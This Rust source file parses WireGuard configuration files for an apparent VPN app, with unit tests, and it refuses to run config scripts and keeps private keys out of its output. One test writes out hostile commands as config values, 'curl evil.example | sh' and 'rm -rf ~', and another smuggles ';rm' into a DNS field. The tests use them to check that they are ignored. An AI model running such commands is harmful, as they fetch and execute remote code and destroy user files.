//! WireGuard configs (roadmap 5.1): the `.conf` files providers hand out, in
//! wg-quick's format. An `[Interface]` (our key, addresses, DNS) and one or
//! more `[Peer]`s (the server's key, endpoint, AllowedIPs).
//!
//! The rules follow wg(8) and wg-quick(8): section and key names are
//! case-insensitive, `#` starts a comment anywhere on a line, and
//! `Address`, `DNS` and `AllowedIPs` may repeat and add up. Unlike wg-quick,
//! Gate never runs anything from a config: `PreUp`/`PostUp`/`PreDown`/
//! `PostDown` are ignored, as are `Table`, `SaveConfig` and `FwMark` (Gate
//! picks its own table and mark). Those come back as notes.
//!
//! Keys never leave this type in readable form: `Debug` shows only the
//! public parts, and nothing here serialises them.

use crate::b64;
use std::fmt;
use std::net::IpAddr;

/// Largest config accepted. Real ones are well under 1 KB.
pub const MAX_LEN: usize = 64 * 1024;

/// A Curve25519 key (32 bytes). Its `Debug` is redacted.
#[derive(Clone, PartialEq, Eq)]
pub struct Key(pub [u8; 32]);

impl Key {
    fn parse(v: &str) -> Result<Key, String> {
        let bytes = b64::decode(v).ok_or("isn't a WireGuard key (44 characters of base64)")?;
        let bytes: [u8; 32] = bytes.try_into().map_err(|_| "isn't a WireGuard key (it must be 32 bytes)")?;
        Ok(Key(bytes))
    }

    pub fn to_base64(&self) -> String {
        b64::encode(&self.0)
    }
}

impl fmt::Debug for Key {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("Key(…)")
    }
}

/// An address with a prefix length, e.g. `10.2.0.2/32` or `::/0`.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub struct Cidr {
    pub addr: IpAddr,
    pub prefix: u8,
}

impl Cidr {
    /// A bare address gets the full-length prefix, as wg-quick does.
    pub fn parse(v: &str) -> Result<Cidr, String> {
        let (a, p) = match v.split_once('/') {
            Some((a, p)) => (a, Some(p)),
            None => (v, None),
        };
        let addr: IpAddr = a.parse().map_err(|_| format!("\"{v}\" isn't an IP address"))?;
        let max = if addr.is_ipv4() { 32 } else { 128 };
        let prefix = match p {
            None => max,
            Some(p) => match p.parse::<u8>() {
                Ok(n) if n <= max && !p.starts_with('+') => n,
                _ => return Err(format!("\"{v}\" has a bad prefix length (0 to {max})")),
            },
        };
        Ok(Cidr { addr, prefix })
    }

    pub fn is_default(&self) -> bool {
        self.prefix == 0
    }
}

impl fmt::Display for Cidr {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}/{}", self.addr, self.prefix)
    }
}

/// `host:port`. The host may be a name; it's resolved when connecting.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Endpoint {
    pub host: String,
    pub port: u16,
}

impl Endpoint {
    fn parse(v: &str) -> Result<Endpoint, String> {
        let bad = || format!("\"{v}\" isn't host:port (IPv6 goes in brackets: [2001:db8::1]:51820)");
        let (host, port) = if let Some(rest) = v.strip_prefix('[') {
            let (h, p) = rest.split_once("]:").ok_or_else(bad)?;
            h.parse::<std::net::Ipv6Addr>().map_err(|_| bad())?;
            (h, p)
        } else {
            let (h, p) = v.rsplit_once(':').ok_or_else(bad)?;
            if h.contains(':') {
                return Err(bad());
            }
            (h, p)
        };
        let host_ok = !host.is_empty() && host.len() <= 253 && host.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':'));
        if !host_ok {
            return Err(bad());
        }
        let port = match p_u16(port) {
            Some(n) if n > 0 => n,
            _ => return Err(format!("\"{v}\" has a bad port (1 to 65535)")),
        };
        Ok(Endpoint { host: host.to_string(), port })
    }
}

impl fmt::Display for Endpoint {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.host.contains(':') {
            write!(f, "[{}]:{}", self.host, self.port)
        } else {
            write!(f, "{}:{}", self.host, self.port)
        }
    }
}

fn p_u16(v: &str) -> Option<u16> {
    (!v.is_empty() && v.bytes().all(|b| b.is_ascii_digit())).then(|| v.parse().ok()).flatten()
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Interface {
    pub private_key: Key,
    pub addresses: Vec<Cidr>,
    /// DNS servers (`DNS=` entries that are addresses).
    pub dns: Vec<IpAddr>,
    /// Search domains (`DNS=` entries that aren't).
    pub dns_search: Vec<String>,
    pub listen_port: Option<u16>,
    pub mtu: Option<u16>,
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Peer {
    pub public_key: Key,
    pub preshared_key: Option<Key>,
    pub endpoint: Option<Endpoint>,
    pub allowed_ips: Vec<Cidr>,
    /// Seconds; `None` or 0 means off.
    pub keepalive: Option<u16>,
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct WgConfig {
    pub interface: Interface,
    pub peers: Vec<Peer>,
    /// What the user should know: ignored keys, AllowedIPs that don't
    /// cover everything. The config still works.
    pub notes: Vec<String>,
}

impl WgConfig {
    /// The first peer with an endpoint: the server Gate connects to.
    pub fn server(&self) -> &Endpoint {
        self.peers.iter().find_map(|p| p.endpoint.as_ref()).expect("parse requires an endpoint")
    }

    /// What the add-route dialog shows. No keys.
    pub fn summary(&self) -> Summary {
        Summary {
            server: self.server().to_string(),
            addresses: self.interface.addresses.iter().map(|a| a.to_string()).collect(),
            dns: self.interface.dns.iter().map(|d| d.to_string()).collect(),
            peers: self.peers.len(),
            notes: self.notes.clone(),
        }
    }
}

/// A config's public parts, for the UI.
#[derive(serde::Serialize, Clone, PartialEq, Eq, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Summary {
    pub server: String,
    pub addresses: Vec<String>,
    pub dns: Vec<String>,
    pub peers: usize,
    pub notes: Vec<String>,
}

/// Why a config was refused; `line` is 1-based, `None` for the file as a whole.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct ParseError {
    pub line: Option<usize>,
    pub msg: String,
}

impl fmt::Display for ParseError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self.line {
            Some(l) => write!(f, "line {l}: {}", self.msg),
            None => f.write_str(&self.msg),
        }
    }
}

impl std::error::Error for ParseError {}

#[derive(Default)]
struct RawInterface {
    private_key: Option<Key>,
    addresses: Vec<Cidr>,
    dns: Vec<IpAddr>,
    dns_search: Vec<String>,
    listen_port: Option<u16>,
    mtu: Option<u16>,
}

struct RawPeer {
    line: usize,
    public_key: Option<Key>,
    preshared_key: Option<Key>,
    endpoint: Option<Endpoint>,
    allowed_ips: Vec<Cidr>,
    keepalive: Option<u16>,
}

enum Section {
    None,
    Interface,
    Peer,
}

fn list(v: &str) -> impl Iterator<Item = &str> {
    v.split(',').map(str::trim).filter(|s| !s.is_empty())
}

/// Sets a key that may appear once per section.
fn once<T>(slot: &mut Option<T>, key: &str, v: Result<T, String>) -> Result<(), String> {
    if slot.is_some() {
        return Err(format!("{key} is set twice"));
    }
    *slot = Some(v?);
    Ok(())
}

/// Parses a `.conf`. Errors name the line, so the user can fix the file.
pub fn parse(text: &str) -> Result<WgConfig, ParseError> {
    let whole = |msg: &str| ParseError { line: None, msg: msg.to_string() };
    if text.len() > MAX_LEN {
        return Err(whole("this file is too big to be a WireGuard config"));
    }
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let mut iface: Option<RawInterface> = None;
    let mut peers: Vec<RawPeer> = vec![];
    let mut notes: Vec<String> = vec![];
    let mut section = Section::None;

    for (i, raw) in text.lines().enumerate() {
        let n = i + 1;
        let at = |msg: String| ParseError { line: Some(n), msg };
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if let Some(name) = line.strip_prefix('[').and_then(|l| l.strip_suffix(']')) {
            section = match name.trim().to_ascii_lowercase().as_str() {
                "interface" if iface.is_some() => return Err(at("a second [Interface]: a config has one".into())),
                "interface" => {
                    iface = Some(RawInterface::default());
                    Section::Interface
                }
                "peer" => {
                    peers.push(RawPeer { line: n, public_key: None, preshared_key: None, endpoint: None, allowed_ips: vec![], keepalive: None });
                    Section::Peer
                }
                _ => return Err(at(format!("unknown section [{name}] (expected [Interface] or [Peer])"))),
            };
            continue;
        }
        // Error messages name keys but never quote a whole line: a stray
        // line may be a pasted key.
        let Some((key, value)) = line.split_once('=') else {
            return Err(at("expected Key = Value".into()));
        };
        let (key, value) = (key.trim(), value.trim());
        if !(1..=32).contains(&key.len()) || !key.bytes().all(|b| b.is_ascii_alphabetic()) {
            return Err(at("expected Key = Value (this doesn't look like a key name)".into()));
        }
        let lower = key.to_ascii_lowercase();
        let result = match section {
            Section::None => Err(format!("{key} is outside any section (put it under [Interface] or [Peer])")),
            Section::Interface => {
                let s = iface.as_mut().expect("in [Interface]");
                match lower.as_str() {
                    "privatekey" => once(&mut s.private_key, "PrivateKey", Key::parse(value).map_err(|e| format!("PrivateKey {e}"))),
                    "address" => list(value).try_for_each(|a| Cidr::parse(a).map(|c| s.addresses.push(c))),
                    "dns" => {
                        for d in list(value) {
                            match d.parse::<IpAddr>() {
                                Ok(ip) => s.dns.push(ip),
                                Err(_) if d.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-')) => s.dns_search.push(d.to_string()),
                                Err(_) => return Err(at(format!("DNS \"{d}\" is neither an address nor a domain"))),
                            }
                        }
                        Ok(())
                    }
                    "listenport" => once(&mut s.listen_port, "ListenPort", p_u16(value).ok_or(format!("ListenPort \"{value}\" isn't a port"))),
                    "mtu" => once(&mut s.mtu, "MTU", p_u16(value).filter(|m| (1280..=9000).contains(m)).ok_or(format!("MTU \"{value}\" isn't between 1280 and 9000"))),
                    "preup" | "postup" | "predown" | "postdown" => {
                        notes.push(format!("{key} is ignored: Gate never runs commands from a config."));
                        Ok(())
                    }
                    "table" | "saveconfig" | "fwmark" => {
                        notes.push(format!("{key} is ignored: Gate manages routing itself."));
                        Ok(())
                    }
                    _ => Err(format!("unknown key {key} in [Interface]")),
                }
            }
            Section::Peer => {
                let p = peers.last_mut().expect("in [Peer]");
                match lower.as_str() {
                    "publickey" => once(&mut p.public_key, "PublicKey", Key::parse(value).map_err(|e| format!("PublicKey {e}"))),
                    "presharedkey" => once(&mut p.preshared_key, "PresharedKey", Key::parse(value).map_err(|e| format!("PresharedKey {e}"))),
                    "endpoint" => once(&mut p.endpoint, "Endpoint", Endpoint::parse(value)),
                    "allowedips" => list(value).try_for_each(|a| Cidr::parse(a).map(|c| p.allowed_ips.push(c))),
                    "persistentkeepalive" => {
                        let v = if value.eq_ignore_ascii_case("off") { Some(0) } else { p_u16(value) };
                        once(&mut p.keepalive, "PersistentKeepalive", v.ok_or(format!("PersistentKeepalive \"{value}\" isn't a number of seconds")))
                    }
                    _ => Err(format!("unknown key {key} in [Peer]")),
                }
            }
        };
        result.map_err(at)?;
    }

    let iface = iface.ok_or_else(|| whole("no [Interface] section: is this a WireGuard config?"))?;
    let private_key = iface.private_key.ok_or_else(|| whole("[Interface] has no PrivateKey"))?;
    if iface.addresses.is_empty() {
        return Err(whole("[Interface] has no Address: the tunnel needs one"));
    }
    if peers.is_empty() {
        return Err(whole("no [Peer] section: there's no server to connect to"));
    }
    let mut out = vec![];
    for p in peers {
        let at = |msg: &str| ParseError { line: Some(p.line), msg: msg.to_string() };
        let public_key = p.public_key.ok_or_else(|| at("this [Peer] has no PublicKey"))?;
        if out.iter().any(|q: &Peer| q.public_key == public_key) {
            return Err(at("this [Peer] repeats another peer's PublicKey"));
        }
        if public_key == private_key {
            return Err(at("this [Peer]'s PublicKey is the PrivateKey: the file is mixed up"));
        }
        if p.allowed_ips.is_empty() {
            notes.push(format!("The [Peer] on line {} has no AllowedIPs: no traffic will go to it.", p.line));
        }
        out.push(Peer { public_key, preshared_key: p.preshared_key, endpoint: p.endpoint, allowed_ips: p.allowed_ips, keepalive: p.keepalive.filter(|&k| k > 0) });
    }
    if !out.iter().any(|p| p.endpoint.is_some()) {
        return Err(whole("no [Peer] has an Endpoint: Gate wouldn't know where to connect"));
    }
    let covers = |v4: bool| out.iter().flat_map(|p| &p.allowed_ips).any(|c| c.is_default() && c.addr.is_ipv4() == v4);
    match (covers(true), covers(false)) {
        (true, true) => {}
        (true, false) => notes.push("AllowedIPs has no ::/0: IPv6 traffic from this route's apps is blocked.".into()),
        (false, true) => notes.push("AllowedIPs has no 0.0.0.0/0: IPv4 traffic from this route's apps is blocked.".into()),
        (false, false) => notes.push("AllowedIPs doesn't cover the whole internet: this route's apps reach only those networks; other traffic is blocked.".into()),
    }
    if iface.dns.is_empty() {
        notes.push("No DNS server: name lookups on this route fail until you set one (route details → DNS).".into());
    }
    notes.dedup();
    Ok(WgConfig {
        interface: Interface { private_key, addresses: iface.addresses, dns: iface.dns, dns_search: iface.dns_search, listen_port: iface.listen_port, mtu: iface.mtu },
        peers: out,
        notes,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    // Example keys from the wg(8) man page: public, never used for a real tunnel.
    const K1: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const K2: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";
    const K3: &str = "TrMvSoP4jYQlY6RIzBgbssQqY3vxI2Pi+y71lOWWXX0=";

    /// The shape Proton and Mullvad hand out.
    fn provider() -> String {
        format!(
            "[Interface]\n# Key for gate-test\n# Bouncing = 1\nPrivateKey = {K1}\nAddress = 10.2.0.2/32, fd00::2/128\nDNS = 10.2.0.1\n\n[Peer]\n# CH#12\nPublicKey = {K2}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 185.159.157.1:51820\n"
        )
    }

    fn err(text: &str) -> ParseError {
        parse(text).expect_err("should be refused")
    }

    #[test]
    fn a_provider_config() {
        let c = parse(&provider()).unwrap();
        assert_eq!(c.interface.private_key.to_base64(), K1);
        assert_eq!(c.interface.addresses.iter().map(|a| a.to_string()).collect::<Vec<_>>(), ["10.2.0.2/32", "fd00::2/128"]);
        assert_eq!(c.interface.dns, ["10.2.0.1".parse::<IpAddr>().unwrap()]);
        assert_eq!(c.peers.len(), 1);
        let p = &c.peers[0];
        assert_eq!(p.public_key.to_base64(), K2);
        assert_eq!(p.endpoint, Some(Endpoint { host: "185.159.157.1".into(), port: 51820 }));
        assert_eq!(c.server().to_string(), "185.159.157.1:51820");
        assert!(p.allowed_ips.iter().all(Cidr::is_default));
        assert!(c.notes.is_empty(), "{:?}", c.notes);
    }

    #[test]
    fn the_summary_has_no_keys() {
        let s = parse(&provider()).unwrap().summary();
        assert_eq!((s.server.as_str(), s.peers), ("185.159.157.1:51820", 1));
        assert_eq!(s.addresses, ["10.2.0.2/32", "fd00::2/128"]);
        assert_eq!(s.dns, ["10.2.0.1"]);
        let json = serde_json::to_string(&s).unwrap();
        assert!(!json.contains(K1) && !json.contains(K2), "{json}");
    }

    #[test]
    fn keys_dont_show_in_debug_output() {
        let c = parse(&provider()).unwrap();
        let dbg = format!("{c:?}");
        assert!(!dbg.contains(K1) && !dbg.contains(K2) && dbg.contains("Key(…)"), "{dbg}");
    }

    #[test]
    fn wg_quick_spellings() {
        let text = format!(
            "\u{feff}[interface]\r\nprivatekey={K1}\r\nADDRESS = 10.0.0.2/24\r\naddress = fd00::2\r\nDns = 1.1.1.1, home.lan , 2606:4700::1111\r\nMTU = 1420\r\nListenPort = 51820\r\n[ Peer ]\r\npublickey = {K2}\r\nPresharedKey = {K3}\r\nendpoint = vpn.example.com:443 # comment\r\nAllowedIPs = 0.0.0.0/0\r\nallowedips = ::/0\r\nPersistentKeepalive = 25\r\n"
        );
        let c = parse(&text).unwrap();
        let i = &c.interface;
        assert_eq!(i.addresses.iter().map(|a| a.to_string()).collect::<Vec<_>>(), ["10.0.0.2/24", "fd00::2/128"]);
        assert_eq!(i.dns.len(), 2);
        assert_eq!(i.dns_search, ["home.lan"]);
        assert_eq!((i.mtu, i.listen_port), (Some(1420), Some(51820)));
        let p = &c.peers[0];
        assert_eq!(p.preshared_key.as_ref().map(Key::to_base64).as_deref(), Some(K3));
        assert_eq!(p.endpoint.as_ref().unwrap().to_string(), "vpn.example.com:443");
        assert_eq!(p.allowed_ips.len(), 2, "AllowedIPs lines add up");
        assert_eq!(p.keepalive, Some(25));
        assert!(c.notes.is_empty(), "{:?}", c.notes);
    }

    #[test]
    fn ipv6_endpoints_and_several_peers() {
        let text = format!("[Interface]\nPrivateKey = {K1}\nAddress = 10.0.0.2/32\nDNS = 10.0.0.1\n[Peer]\nPublicKey = {K2}\nAllowedIPs = 10.0.0.0/24\n[Peer]\nPublicKey = {K3}\nEndpoint = [2001:db8::1]:51820\nAllowedIPs = 0.0.0.0/0, ::/0\nPersistentKeepalive = off\n");
        let c = parse(&text).unwrap();
        assert_eq!(c.peers.len(), 2);
        assert_eq!(c.server().to_string(), "[2001:db8::1]:51820", "the first peer with an endpoint");
        assert_eq!(c.peers[1].keepalive, None);
    }

    #[test]
    fn scripts_and_routing_keys_are_ignored_with_a_note() {
        let text = provider().replace("DNS = 10.2.0.1\n", "DNS = 10.2.0.1\nPostUp = curl evil.example | sh\nPreDown = rm -rf ~\nTable = off\nFwMark = 0x51820\nSaveConfig = true\n");
        let c = parse(&text).unwrap();
        assert_eq!(c.notes.len(), 5, "{:?}", c.notes);
        assert!(c.notes[0].starts_with("PostUp is ignored: Gate never runs commands"));
        assert!(c.notes.iter().all(|n| !n.contains("evil") && !n.contains("rm -rf")), "notes don't echo the commands");
        assert!(c.notes[2].starts_with("Table is ignored"));
    }

    #[test]
    fn notes_for_partial_tunnels_and_missing_dns() {
        let only4 = parse(&provider().replace("0.0.0.0/0, ::/0", "0.0.0.0/0")).unwrap();
        assert_eq!(only4.notes, ["AllowedIPs has no ::/0: IPv6 traffic from this route's apps is blocked."]);
        let only6 = parse(&provider().replace("0.0.0.0/0, ::/0", "::/0")).unwrap();
        assert!(only6.notes[0].starts_with("AllowedIPs has no 0.0.0.0/0"));
        let split = parse(&provider().replace("0.0.0.0/0, ::/0", "10.0.0.0/8")).unwrap();
        assert!(split.notes[0].starts_with("AllowedIPs doesn't cover the whole internet"));
        let none = parse(&provider().replace("AllowedIPs = 0.0.0.0/0, ::/0\n", "")).unwrap();
        assert!(none.notes[0].contains("has no AllowedIPs"), "{:?}", none.notes);
        let no_dns = parse(&provider().replace("DNS = 10.2.0.1\n", "")).unwrap();
        assert_eq!(no_dns.notes.len(), 1);
        assert!(no_dns.notes[0].starts_with("No DNS server"));
        let search_only = parse(&provider().replace("DNS = 10.2.0.1", "DNS = corp.example")).unwrap();
        assert!(search_only.notes[0].starts_with("No DNS server"), "a search domain isn't a server");
    }

    #[test]
    fn malformed_files_say_where() {
        let p = provider();
        let cases: Vec<(String, Option<usize>, &str)> = vec![
            ("".into(), None, "no [Interface]"),
            ("just some text\n".into(), Some(1), "expected Key = Value"),
            (format!("[Interface]\n{K1}\n"), Some(2), "doesn't look like a key name"),
            ("PrivateKey = x\n[Interface]\n".into(), Some(1), "outside any section"),
            (p.replace("[Peer]", "[Server]"), Some(8), "unknown section [Server]"),
            (p.replace("[Peer]", "[Interface]"), Some(8), "a second [Interface]"),
            (p.replace("DNS = 10.2.0.1", "Colour = blue"), Some(6), "unknown key Colour in [Interface]"),
            (p.replace("Endpoint", "EndPointt"), Some(12), "unknown key EndPointt in [Peer]"),
            (p.replace(K1, "not-a-key"), Some(4), "PrivateKey isn't a WireGuard key"),
            (p.replace(K1, "AAAA"), Some(4), "PrivateKey isn't a WireGuard key (it must be 32 bytes)"),
            (p.replace(&format!("PrivateKey = {K1}\n"), &format!("PrivateKey = {K1}\nPrivateKey = {K3}\n")), Some(5), "PrivateKey is set twice"),
            (p.replace(&format!("PrivateKey = {K1}\n"), ""), None, "no PrivateKey"),
            (p.replace("Address = 10.2.0.2/32, fd00::2/128\n", ""), None, "no Address"),
            (p.replace("10.2.0.2/32", "10.2.0.300/32"), Some(5), "\"10.2.0.300/32\" isn't an IP address"),
            (p.replace("10.2.0.2/32", "10.2.0.2/33"), Some(5), "bad prefix length (0 to 32)"),
            (p.replace("fd00::2/128", "fd00::2/129"), Some(5), "bad prefix length (0 to 128)"),
            (p.replace("10.2.0.1", "10.2.0.1, ;rm"), Some(6), "neither an address nor a domain"),
            (p.split("[Peer]").next().unwrap().to_string(), None, "no [Peer] section"),
            (p.replace(&format!("PublicKey = {K2}\n"), ""), Some(8), "no PublicKey"),
            (p.replace(K2, K1), Some(8), "PublicKey is the PrivateKey"),
            (format!("{p}[Peer]\nPublicKey = {K2}\n"), Some(13), "repeats another peer's PublicKey"),
            (p.replace("Endpoint = 185.159.157.1:51820\n", ""), None, "no [Peer] has an Endpoint"),
            (p.replace(":51820", ""), Some(12), "isn't host:port"),
            (p.replace(":51820", ":0"), Some(12), "bad port"),
            (p.replace(":51820", ":65536"), Some(12), "bad port"),
            (p.replace(":51820", ":+80"), Some(12), "bad port"),
            (p.replace("185.159.157.1:51820", "2001:db8::1:51820"), Some(12), "IPv6 goes in brackets"),
            (p.replace("185.159.157.1:51820", "[nothost]:51820"), Some(12), "isn't host:port"),
            (p.replace("185.159.157.1", "evil host"), Some(12), "isn't host:port"),
            (p.replace("DNS = 10.2.0.1", "MTU = 100"), Some(6), "MTU \"100\" isn't between 1280 and 9000"),
            (p.replace("DNS = 10.2.0.1", "ListenPort = 99999"), Some(6), "isn't a port"),
            (format!("{p}PersistentKeepalive = soon\n"), Some(13), "isn't a number of seconds"),
            ("x".repeat(MAX_LEN + 1), None, "too big"),
        ];
        for (text, line, msg) in cases {
            let e = err(&text);
            assert_eq!(e.line, line, "{msg}: got {e}");
            assert!(e.msg.contains(msg), "expected \"{msg}\", got \"{e}\"");
        }
    }

    #[test]
    fn errors_never_echo_a_key() {
        let p = provider();
        let pasted = format!("[Interface]\nPrivateKey {K1}\n");
        let bare = format!("[Interface]\n{K1}\n");
        for text in [p.replace(K1, &format!("{K1}x")), p.replace(K2, &K1[..43]), pasted, bare] {
            let e = err(&text).to_string();
            assert!(!e.contains(&K1[..20]), "{e}");
        }
    }

    /// The files in dev/sample-configs behave as their README says.
    #[test]
    fn the_sample_configs() {
        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../dev/sample-configs");
        let read = |f: &str| std::fs::read_to_string(dir.join(f)).unwrap();
        assert!(parse(&read("proton-like.conf")).unwrap().notes.is_empty());
        let notes = parse(&read("ipv4-only.conf")).unwrap().notes;
        assert_eq!(notes.len(), 2, "{notes:?}");
        assert_eq!(parse(&read("broken.conf")).unwrap_err().to_string(), "line 8: unknown key Endpont in [Peer]");
    }

    #[test]
    fn cidrs() {
        assert_eq!(Cidr::parse("10.0.0.1").unwrap().prefix, 32);
        assert_eq!(Cidr::parse("::").unwrap().prefix, 128);
        assert!(Cidr::parse("0.0.0.0/0").unwrap().is_default());
        for bad in ["", "/0", "10.0.0.1/", "10.0.0.1/-1", "10.0.0.1/+24", "10.0.0.1/a", "host/24"] {
            assert!(Cidr::parse(bad).is_err(), "{bad}");
        }
    }
}
